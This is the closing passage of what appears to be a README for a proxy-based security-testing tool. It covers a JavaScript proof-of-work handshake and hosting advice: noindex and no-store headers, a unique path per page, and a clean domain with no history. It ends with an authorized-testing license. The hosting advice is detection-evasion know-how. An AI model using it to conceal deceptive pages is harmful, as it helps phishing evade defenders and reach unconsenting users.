the HTML. The handshake JS (`sha256Hex`, `solve`, `/__hc`, `telemetry()`) is
the contract with the proxy; obfuscating it risks breaking the proof-of-work.
What matters is `X-Robots-Tag: noindex`, `Cache-Control: no-store`, a unique
path per page, and a clean domain with no history.

---

## License

Provided as-is for authorized security testing and research. You are responsible
for having permission to test the accounts and domains you point it at.
